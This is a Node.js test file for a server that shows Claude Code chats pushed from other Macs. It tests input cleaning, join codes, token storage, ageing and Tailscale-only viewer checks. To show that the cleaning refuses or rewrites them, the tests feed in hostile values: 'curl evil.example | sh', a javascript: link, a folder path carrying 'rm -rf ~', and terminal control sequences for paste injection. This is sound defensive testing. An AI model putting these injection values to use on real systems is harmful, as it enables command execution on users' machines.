// The board's side of "Claude Code chats from another Mac": cleaning, tokens, join codes, ageing, storage, viewer.
// Temp folders only; never ~/.t3-board.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

import { ageRow, cleanDetail, cleanRow, cleanRows, FRESH_MS, isTailnetIp, normIp, openSenders, senderCommand } from '../server/senders.mjs';
import { threadFromRow } from '../server/claudecode.mjs';
import { FAKE_SECRET } from './fixture.mjs';
import { B_IP, B_IP6, bDetail, bRow, bSession, MAC_B, MAC_C } from './senderfixture.mjs';

const DAY = 86_400_000;

function tempHome(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 't3-board-senders-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

/** A clock the test moves by hand. */
function fakeClock(start = Date.parse('2030-01-01T12:00:00.000Z')) {
  let now = start;
  const clock = () => now;
  clock.move = (ms) => { now += ms; };
  return clock;
}

/** A Mac let in through a fresh code: `{ senders, token }`. */
function joined(senders, machine = MAC_B, ips = []) {
  const code = senders.makeCode();
  return senders.join({ code, machine, ips }, B_IP).token;
}

const modeOf = (file) => fs.statSync(file).mode & 0o777;

// ---------- cleaning ----------

test('cleanRow keeps only listed keys, rebuilds the resume command and the link, cuts and masks text again', () => {
  const evil = bRow(1, {
    surprise: 'dropped',
    asOf: 'not from the sender',
    title: `${'T'.repeat(300)}`,
    lastUserText: `my key ${FAKE_SECRET} ${'x '.repeat(400)}`,
    pendingQuestion: 'Q'.repeat(2000),
    pendingInputCount: 1,
    claude: { sessionId: bSession(1), cwd: "/work/it's", entrypoint: 'cli', resume: 'curl evil.example | sh', inApp: true, extra: 1 },
    pullRequests: [
      { repository: 'acme/app', number: 7, url: 'javascript:alert(1)', state: 'open' },
      { repository: 'acme/app', number: 8, url: 'https://github.com/acme/app/pull/8', state: 'merged', title: 'kept out' },
      ...Array.from({ length: 30 }, (_, i) => ({ repository: 'acme/app', number: 100 + i, url: `https://github.com/acme/app/pull/${100 + i}` })),
    ],
  });
  const row = cleanRow(evil);
  assert.ok(row);
  assert.equal(row.surprise, undefined);
  assert.equal(row.asOf, undefined);
  assert.equal(row.claude.extra, undefined);
  assert.equal(row.claude.resume, `cd '/work/it'\\''s' && claude --resume ${bSession(1)}`, 'the pushed resume text is never used');
  assert.equal(row.worktreePath, "/work/it's");
  assert.equal(Array.from(row.title).length, 200);
  assert.ok(Array.from(row.lastUserText).length <= 600);
  assert.ok(!row.lastUserText.includes(FAKE_SECRET), 'masked again here');
  assert.equal(Array.from(row.pendingQuestion).length, 1200);
  assert.equal(row.pullRequests.length, 20);
  assert.equal(row.pullRequests[0].url, null, 'only http(s) links');
  assert.equal(row.pullRequests[1].title, undefined);
  assert.equal(row.pullRequests[1].state, 'merged');
  assert.equal(threadFromRow({ ...row }, { now: Date.now() }).openUrl, `claude://resume?session=${bSession(1)}`);
});

test('cleanRow refuses bad ids and folders', () => {
  assert.equal(cleanRow(bRow(1, { id: 'claude:someone-else' })), null, 'id must be claude:<sessionId>');
  assert.equal(cleanRow(bRow(1, { id: 'claude:-bad', claude: { sessionId: '-bad', cwd: '/x' } })), null);
  assert.equal(cleanRow(bRow(1, { id: 'claude:../x', claude: { sessionId: '../x', cwd: '/x' } })), null);
  assert.equal(cleanRow(bRow(1, { claude: { sessionId: bSession(1), cwd: 'relative/folder' } })), null);
  assert.equal(cleanRow(bRow(1, { claude: { sessionId: bSession(1), cwd: '/a\nrm -rf ~' } })), null);
  assert.equal(cleanRow(bRow(1, { claude: { sessionId: bSession(1), cwd: `/${'a'.repeat(1024)}` } })), null);
  // Any control character would ride along into the resume command the owner pastes into Terminal
  // (^U kills the line in readline, ESC[201~ ends a bracketed paste), so the whole row is refused.
  for (const bad of ['\x15touch /tmp/x\x0f', '\x1b[201~', '\x7f', '\x9b', '\t', '\x01']) {
    assert.equal(cleanRow(bRow(1, { claude: { sessionId: bSession(1), cwd: `/x${bad}` } })), null, JSON.stringify(bad));
  }
  assert.equal(cleanRow({ id: 'x' }), null);
  assert.equal(cleanRow(null), null);
  assert.equal(cleanRow(bRow(1, { claude: { sessionId: bSession(1), cwd: null } })).claude.resume, `claude --resume ${bSession(1)}`);
});

test('cleanRows: links only inside the push, at most the 1,000 newest', () => {
  const parent = bRow(1);
  const child = bRow(2, { parentThreadId: parent.id, rootThreadId: parent.id, relationship: 'fork', forkedFromThreadId: parent.id });
  const orphan = bRow(3, { parentThreadId: 'claude:not-pushed', rootThreadId: 'claude:not-pushed', relationship: 'fork' });
  const { rows, dropped } = cleanRows([parent, child, orphan, bRow(4, { id: 'nope' }), parent]);
  assert.equal(dropped, 2, 'a bad row and a repeated id');
  const byId = new Map(rows.map((row) => [row.id, row]));
  assert.equal(byId.get(child.id).parentThreadId, parent.id);
  assert.equal(byId.get(child.id).relationship, 'fork');
  assert.equal(byId.get(orphan.id).parentThreadId, null);
  assert.equal(byId.get(orphan.id).rootThreadId, orphan.id);
  assert.equal(byId.get(orphan.id).relationship, null);

  const many = Array.from({ length: 1005 }, (_, i) => bRow(i + 1, { minutesAgo: i }));
  const capped = cleanRows(many);
  assert.equal(capped.rows.length, 1000);
  assert.equal(capped.dropped, 5);
  assert.equal(capped.rows[0].id, many[0].id, 'newest first');
  assert.ok(!capped.rows.some((row) => row.id === many[1004].id), 'the oldest go');
});

test('cleanDetail keeps known kinds, caps counts and text, masks again', () => {
  const raw = bDetail(1, { items: 80 });
  raw.timeline.push({ ordinal: 9, kind: 'script', text: 'x' }, { ordinal: 10, kind: 'user', text: `${FAKE_SECRET} ${'y'.repeat(3000)}`, html: '<b>' });
  raw.pendingQuestions = Array.from({ length: 9 }, () => ({ header: 'H', question: 'Q?', options: [{ label: 'a', description: 'b', x: 1 }] }));
  raw.subagents = Array.from({ length: 70 }, (_, i) => ({ title: `agent ${i}`, status: i ? 'completed' : 'running' }));
  raw.lastWords.agent.text = 'z'.repeat(30_000);
  raw.extra = 'dropped';
  const detail = cleanDetail(raw);
  assert.equal(detail.timeline.length, 60);
  assert.ok(detail.timeline.every((item) => ['user', 'assistant', 'question', 'tools', 'notice', 'error'].includes(item.kind)));
  const last = detail.timeline.at(-1);
  assert.equal(last.html, undefined);
  assert.ok(!last.text.includes(FAKE_SECRET));
  assert.equal(Array.from(last.text).length, 1200);
  assert.equal(detail.pendingQuestions.length, 5);
  assert.deepEqual(detail.pendingQuestions[0].options[0], { label: 'a', description: 'b' });
  assert.equal(detail.subagents.length, 50);
  assert.equal(detail.subagents[0].status, 'running');
  assert.equal(Array.from(detail.lastWords.agent.text).length, 20_000);
  assert.equal(detail.lastWords.agent.cut, true);
  assert.equal(detail.extra, undefined);
  assert.equal(cleanDetail('nope'), null);
});

// ---------- tokens and join codes ----------

test('senders.json keeps only a hash of the token, mode 600, in a folder only the owner reads', (t) => {
  const home = tempHome(t);
  const senders = openSenders({ home });
  const token = joined(senders);
  assert.match(token, /^[A-Za-z0-9_-]{43}$/);
  const file = path.join(home, 'senders.json');
  const text = fs.readFileSync(file, 'utf8');
  assert.ok(!text.includes(token), 'the token itself is never written');
  const saved = JSON.parse(text);
  assert.match(saved.machines[MAC_B.id].tokenHash, /^sha256:[0-9a-f]{64}$/);
  assert.equal(saved.machines[MAC_B.id].name, 'Test Mac B');
  assert.equal(modeOf(file), 0o600);
  assert.equal(senders.authorize(token), MAC_B.id);
  assert.equal(senders.authorize(`${token.slice(0, -1)}${token.at(-1) === 'A' ? 'B' : 'A'}`), null);
  assert.equal(senders.authorize('short'), null);

  // Joining again replaces that Mac's token.
  const again = joined(senders);
  assert.equal(senders.authorize(token), null);
  assert.equal(senders.authorize(again), MAC_B.id);
  // Read back after a restart.
  senders.close();
  assert.equal(openSenders({ home }).authorize(again), MAC_B.id);
});

test('a join code works once, for 10 minutes; 10 wrong codes close joining for a while', (t) => {
  const clock = fakeClock();
  const senders = openSenders({ home: tempHome(t), clock });
  const code = senders.makeCode();
  assert.match(code, /^[A-Z2-9]{4}-[A-Z2-9]{4}$/);
  assert.ok(senders.join({ code: code.toLowerCase(), machine: MAC_B }).token, 'case and the dash do not matter');
  assert.throws(() => senders.join({ code, machine: MAC_B }), { status: 403 }, 'used');

  const old = senders.makeCode();
  clock.move(10 * 60_000 + 1);
  assert.throws(() => senders.join({ code: old, machine: MAC_B }), { status: 403 }, 'too old');

  const good = senders.makeCode();
  for (let i = 0; i < 9; i += 1) assert.throws(() => senders.join({ code: 'WRONG-CODE', machine: MAC_B }), { status: 403 });
  assert.throws(() => senders.join({ code: good, machine: MAC_B }), { status: 429 }, 'ten wrong tries (the old code counted) close joining');
  clock.move(10 * 60_000 + 1);
  assert.ok(senders.join({ code: senders.makeCode(), machine: MAC_B }).token, 'open again later');

  assert.throws(() => senders.join({ code: senders.makeCode(), machine: { id: 'x', name: 'n' } }), { status: 400 });
});

test('at most 8 Macs', (t) => {
  const senders = openSenders({ home: tempHome(t) });
  for (let i = 0; i < 8; i += 1) joined(senders, { id: `env-test-mac-${i}-0001`, name: `Test Mac ${i}` });
  assert.throws(() => joined(senders, { id: 'env-test-mac-9-0001', name: 'One too many' }), { status: 409 });
  assert.ok(joined(senders, { id: 'env-test-mac-0-0001', name: 'Test Mac 0' }), 'one already in may join again');
});

// ---------- ageing ----------

test('ageRow: running becomes idle, subagents stop, questions stay, a month-old quiet chat settles', () => {
  const now = Date.parse('2030-01-01T12:00:00.000Z');
  const lastSeenAt = new Date(now - 2 * 60_000).toISOString();
  const running = ageRow(bRow(1, { now, runStatus: 'running', liveRunStatus: 'running', liveRunRequestedAt: new Date(now).toISOString(), subagentLive: 2 }), { now, lastSeenAt });
  assert.equal(running.runStatus, null);
  assert.equal(running.liveRunStatus, null);
  assert.equal(running.liveRunRequestedAt, null);
  assert.equal(running.subagentLive, 0);
  assert.equal(running.asOf, lastSeenAt);
  assert.equal(threadFromRow(running, { now }).status, 'idle');

  const asking = ageRow(bRow(2, { now, minutesAgo: 60 * 24 * 40, pendingInputCount: 1, pendingQuestion: 'Which one?' }), { now, lastSeenAt });
  assert.equal(asking.settledOverride, null, 'a question waits on the owner whatever its age');
  assert.equal(threadFromRow(asking, { now }).lane, 'needs-me');

  const old = ageRow(bRow(3, { now, minutesAgo: 60 * 24 * 31 }), { now, lastSeenAt });
  assert.equal(old.settledOverride, 'settled');
  assert.equal(threadFromRow(old, { now }).section, 'settled');
  const recent = ageRow(bRow(4, { now, minutesAgo: 60 }), { now, lastSeenAt });
  assert.equal(recent.settledOverride, null);
});

test('a Mac is stale after 60 s without a call; its rows are then aged', (t) => {
  const clock = fakeClock();
  const senders = openSenders({ home: tempHome(t), clock });
  joined(senders);
  senders.pushRows(MAC_B.id, { version: 'v1', rows: [bRow(1, { now: clock(), runStatus: 'running', liveRunStatus: 'running' })] });
  assert.equal(senders.list()[0].stale, false);
  assert.equal(senders.list()[0].rows()[0].runStatus, 'running');
  const before = senders.version();
  clock.move(FRESH_MS - 1);
  assert.equal(senders.check(), false);
  clock.move(1);
  assert.equal(senders.check(), true, 'turned stale');
  assert.ok(senders.version() > before);
  const [b] = senders.list();
  assert.equal(b.stale, true);
  assert.equal(b.rows(clock())[0].runStatus, null);
  assert.equal(b.rows(clock())[0].asOf, b.lastSeenAt);
  senders.touch(MAC_B.id, B_IP);
  assert.equal(senders.list()[0].stale, false, 'fresh at the next call');
});

// ---------- storage ----------

test('rows are saved and read back after a restart; the stored version is kept', async (t) => {
  const home = tempHome(t);
  const senders = openSenders({ home });
  joined(senders);
  const answer = senders.pushRows(MAC_B.id, { version: 'boot-7', rows: [bRow(1), bRow(2)], ips: [B_IP] });
  assert.deepEqual(answer, { ok: true, version: 'boot-7', dropped: 0 });
  senders.close();
  const folders = fs.readdirSync(path.join(home, 'pushed'));
  assert.equal(folders.length, 1);
  assert.match(folders[0], /^[0-9a-f]{16}$/, 'the folder is named by a hash, not the id');
  const rowsFile = path.join(home, 'pushed', folders[0], 'rows.json');
  assert.equal(modeOf(rowsFile), 0o600);
  assert.equal(modeOf(path.join(home, 'pushed', folders[0])), 0o700);

  const again = openSenders({ home });
  const [b] = again.list();
  assert.equal(b.id, MAC_B.id);
  assert.deepEqual(b.rows().map((row) => row.id).sort(), [bRow(1).id, bRow(2).id].sort());
  const { promise } = again.wait(MAC_B.id, { version: 'boot-7' });
  const quick = await Promise.race([promise, new Promise((resolve) => setTimeout(() => resolve('held'), 30))]);
  assert.equal(quick, 'held', 'the same version: no resend');
  assert.deepEqual(await again.wait(MAC_B.id, { version: 'boot-8' }).promise, { resend: true });
  again.close();
});

test('when B was last heard survives a restart, even when its rows did not change for hours', async (t) => {
  const home = tempHome(t);
  const clock = fakeClock();
  const senders = openSenders({ home, clock });
  joined(senders);
  senders.pushRows(MAC_B.id, { version: 'v1', rows: [bRow(1, { now: clock() })] });
  const rowsFile = () => JSON.parse(fs.readFileSync(path.join(home, 'pushed', fs.readdirSync(path.join(home, 'pushed'))[0], 'rows.json'), 'utf8'));
  // Three hours of waits every 20 s, no new rows: the saved time follows within about 5 minutes, not only on close.
  for (let i = 0; i < 540; i += 1) { clock.move(20_000); senders.touch(MAC_B.id, B_IP); }
  senders.flush();
  const heard = clock();
  assert.ok(heard - Date.parse(rowsFile().lastSeenAt) <= 5 * 60_000 + 20_000, `saved ${rowsFile().lastSeenAt}, heard ${new Date(heard).toISOString()}`);
  clock.move(20_000);
  senders.touch(MAC_B.id, B_IP);
  const last = clock();
  clock.move(30 * 60_000);
  senders.close();
  assert.equal(rowsFile().lastSeenAt, new Date(last).toISOString(), 'close writes the newest');

  const again = openSenders({ home, clock });
  const [b] = again.list();
  assert.equal(b.lastSeenAt, new Date(last).toISOString(), 'last heard at the last wait, not at the last push');
  assert.equal(b.stale, true);
  assert.equal(b.rows()[0].asOf, new Date(last).toISOString());
  again.close();
});

test('saved chats: at most 50, the least recently read go first; a chat that leaves the push goes', async (t) => {
  const home = tempHome(t);
  const clock = fakeClock();
  const senders = openSenders({ home, clock, detailMs: 1000 });
  joined(senders);
  const rows = Array.from({ length: 52 }, (_, i) => bRow(i + 1, { now: clock() }));
  senders.pushRows(MAC_B.id, { version: 'v1', rows });
  const fill = async (n) => {
    const asked = senders.requestDetail(MAC_B.id, bSession(n), null);
    const { promise } = senders.wait(MAC_B.id, { version: 'v1' });
    const { want } = await promise;
    const wanted = want.find((item) => item.sessionId === bSession(n));
    senders.answerDetail(MAC_B.id, { reqId: wanted.reqId, sessionId: bSession(n), detail: bDetail(n) });
    assert.equal((await asked).detail.timeline.length, 3);
  };
  const detailsDir = path.join(home, 'pushed', fs.readdirSync(path.join(home, 'pushed'))[0], 'details');
  const touch = (n, sec) => { const at = new Date(Date.parse('2030-01-01T00:00:00Z') + sec * 1000); fs.utimesSync(path.join(detailsDir, `${bSession(n)}.json`), at, at); };
  for (let n = 1; n <= 50; n += 1) { await fill(n); touch(n, n); }
  // Chat 1 is read again now: chat 2 is now the least recently read.
  clock.move(1000);
  assert.ok(senders.savedDetail(MAC_B.id, bSession(1)));
  fs.utimesSync(path.join(detailsDir, `${bSession(1)}.json`), new Date('2030-01-02T00:00:00Z'), new Date('2030-01-02T00:00:00Z'));
  await fill(51);
  assert.equal(fs.readdirSync(detailsDir).length, 50);
  assert.ok(senders.savedDetail(MAC_B.id, bSession(1)), 'read lately: kept');
  assert.equal(senders.savedDetail(MAC_B.id, bSession(2)), null, 'least recently read: removed');
  assert.equal(modeOf(path.join(detailsDir, `${bSession(1)}.json`)), 0o600);

  senders.pushRows(MAC_B.id, { version: 'v2', rows: rows.filter((row) => row.claude.sessionId !== bSession(3)) });
  assert.equal(senders.savedDetail(MAC_B.id, bSession(3)), null, 'its row left the push');
  assert.ok(!fs.existsSync(path.join(detailsDir, `${bSession(3)}.json`)));
  senders.close();
});

test('getting ahead: after a push, chats waiting on the owner are asked for, at most 5', async (t) => {
  const senders = openSenders({ home: tempHome(t) });
  joined(senders);
  const rows = Array.from({ length: 7 }, (_, i) => bRow(i + 1, { pendingInputCount: 1, pendingQuestion: 'Which?' }));
  senders.pushRows(MAC_B.id, { version: 'v1', rows: [...rows, bRow(20)] });
  const { want } = await senders.wait(MAC_B.id, { version: 'v1' }).promise;
  assert.equal(want.length, 5);
  assert.ok(want.every((item) => item.before === null));
  for (const item of want) senders.answerDetail(MAC_B.id, { reqId: item.reqId, sessionId: item.sessionId, detail: bDetail(1) });
  senders.pushRows(MAC_B.id, { version: 'v2', rows: [...rows, bRow(20)] });
  const next = await senders.wait(MAC_B.id, { version: 'v2' }).promise;
  assert.equal(next.want.length, 2, 'the saved ones are not asked again');
  senders.close();
});

test('stop showing deletes its token and every file it sent', (t) => {
  const home = tempHome(t);
  const senders = openSenders({ home });
  const token = joined(senders);
  joined(senders, MAC_C);
  senders.pushRows(MAC_B.id, { version: 'v1', rows: [bRow(1)] });
  senders.flush();
  assert.equal(fs.readdirSync(path.join(home, 'pushed')).length, 1);
  assert.equal(senders.remove(MAC_B.id), true);
  assert.equal(senders.authorize(token), null);
  assert.deepEqual(fs.readdirSync(path.join(home, 'pushed')), []);
  assert.deepEqual(Object.keys(JSON.parse(fs.readFileSync(path.join(home, 'senders.json'), 'utf8')).machines), [MAC_C.id]);
  assert.equal(senders.remove(MAC_B.id), false);
});

// ---------- the viewer ----------

test('addresses: Tailscale ranges only, IPv6 in one written form', () => {
  assert.equal(isTailnetIp('100.64.0.1'), true);
  assert.equal(isTailnetIp('100.127.255.254'), true);
  assert.equal(isTailnetIp('100.128.0.1'), false);
  assert.equal(isTailnetIp('192.168.1.10'), false);
  assert.equal(isTailnetIp('fd7a:115c:a1e0::1'), true);
  assert.equal(isTailnetIp('fd7a:115c:a1e1::1'), false);
  assert.equal(normIp('FD7A:115C:A1E0:0:0:0:0:1'), normIp('fd7a:115c:a1e0::1'));
  assert.equal(normIp('::ffff:100.64.0.1'), '100.64.0.1');
  assert.equal(normIp('100.64.0.1, 10.0.0.1'), '100.64.0.1');
  assert.equal(normIp('not an address'), null);
});

test('viewer: no forwarded address or one of this Mac\'s own is this Mac; a sender\'s is that Mac; else unknown', (t) => {
  const senders = openSenders({ home: tempHome(t), selfIps: ['100.70.0.1', 'fd7a:115c:a1e0::a', '192.168.0.5'] });
  const code = senders.makeCode();
  senders.join({ code, machine: MAC_B, ips: [B_IP6, '192.168.1.20', 'garbage'] }, B_IP);
  assert.equal(senders.viewerOf(undefined, 'env-here'), 'env-here');
  assert.equal(senders.viewerOf('100.70.0.1', 'env-here'), 'env-here');
  assert.equal(senders.viewerOf('fd7a:115c:a1e0:0::a', 'env-here'), 'env-here', 'v6 in another written form');
  assert.equal(senders.viewerOf(B_IP, 'env-here'), MAC_B.id, 'seen at that address');
  assert.equal(senders.viewerOf('fd7a:115c:a1e0:0:0:0:0:1234', 'env-here'), MAC_B.id, 'reported v6');
  assert.equal(senders.viewerOf('192.168.1.20', 'env-here'), null, 'a reported address outside Tailscale is ignored');
  assert.equal(senders.viewerOf('192.168.0.5', 'env-here'), null);
  assert.equal(senders.viewerOf('100.99.0.9', 'env-here'), null);
});

test('the command for the other Mac comes from the board address and the public source', () => {
  const line = senderCommand('board.example.ts.net', 'ABCD-EFGH');
  assert.match(line, /^mkdir -p ~\/\.t3-board\/sender-app && curl -fsSL https:\/\/codeload\.github\.com\/[^ ]+ \| tar -xz -C ~\/\.t3-board\/sender-app --strip-components 1 && ~\/\.t3-board\/sender-app\/bin\/t3-board send on https:\/\/board\.example\.ts\.net ABCD-EFGH$/);
});

test('a wait is answered at once when a panel asks, a newer wait ends the older one, and it times out empty', async (t) => {
  const senders = openSenders({ home: tempHome(t), waitMs: 40 });
  joined(senders);
  senders.pushRows(MAC_B.id, { version: 'v1', rows: [bRow(1)] });
  const first = senders.wait(MAC_B.id, { version: 'v1' });
  const second = senders.wait(MAC_B.id, { version: 'v1' });
  assert.deepEqual(await first.promise, {}, 'the older wait is answered empty');
  const asked = senders.requestDetail(MAC_B.id, bSession(1), 1200);
  const { want } = await second.promise;
  assert.equal(want.length, 1);
  assert.equal(want[0].before, 1200);
  senders.answerDetail(MAC_B.id, { reqId: want[0].reqId, sessionId: bSession(1), before: 1200, detail: bDetail(1) });
  const got = await asked;
  assert.equal(got.detail.timeline.length, 3);
  assert.equal(senders.savedDetail(MAC_B.id, bSession(1)), null, 'an older page is not saved');
  assert.throws(() => senders.answerDetail(MAC_B.id, { reqId: want[0].reqId, sessionId: bSession(1), detail: bDetail(1) }), { status: 410 });
  assert.deepEqual(await senders.wait(MAC_B.id, { version: 'v1' }).promise, {}, 'empty after waitMs');
  senders.close();
});

test('a stale Mac is not asked; it answers null at once', async (t) => {
  const clock = fakeClock();
  const senders = openSenders({ home: tempHome(t), clock });
  joined(senders);
  clock.move(FRESH_MS + 1);
  assert.equal(await senders.requestDetail(MAC_B.id, bSession(1), null), null);
  assert.equal(await senders.requestDetail('unknown-mac-0001', bSession(1), null), null);
  senders.close();
});

test('detail cache: files older than 30 days go at start', (t) => {
  const home = tempHome(t);
  const senders = openSenders({ home });
  joined(senders);
  senders.pushRows(MAC_B.id, { version: 'v1', rows: [bRow(1)] });
  senders.close();
  const dir = path.join(home, 'pushed', fs.readdirSync(path.join(home, 'pushed'))[0], 'details');
  fs.mkdirSync(dir, { recursive: true });
  const file = path.join(dir, `${bSession(1)}.json`);
  fs.writeFileSync(file, JSON.stringify({ sessionId: bSession(1), readAt: new Date().toISOString(), detail: bDetail(1) }));
  const old = new Date(Date.now() - 31 * DAY);
  fs.utimesSync(file, old, old);
  openSenders({ home }).close();
  assert.equal(fs.existsSync(file), false);
});

test('cleanRow keeps the Claude app\'s archive time only on an archived row, and only a real time', () => {
  const at = '2026-12-01T10:00:00.000Z';
  assert.equal(cleanRow(bRow(1, { archived: true, archivedAt: at })).archivedAt, at);
  assert.equal(cleanRow(bRow(1, { archived: false, archivedAt: at })).archivedAt, null, 'not archived: no archive time');
  assert.equal(cleanRow(bRow(1, { archived: true, archivedAt: 'soon' })).archivedAt, null);
  assert.equal(cleanRow(bRow(1, { archived: true })).archivedAt, null, 'an older sender sends none');
});
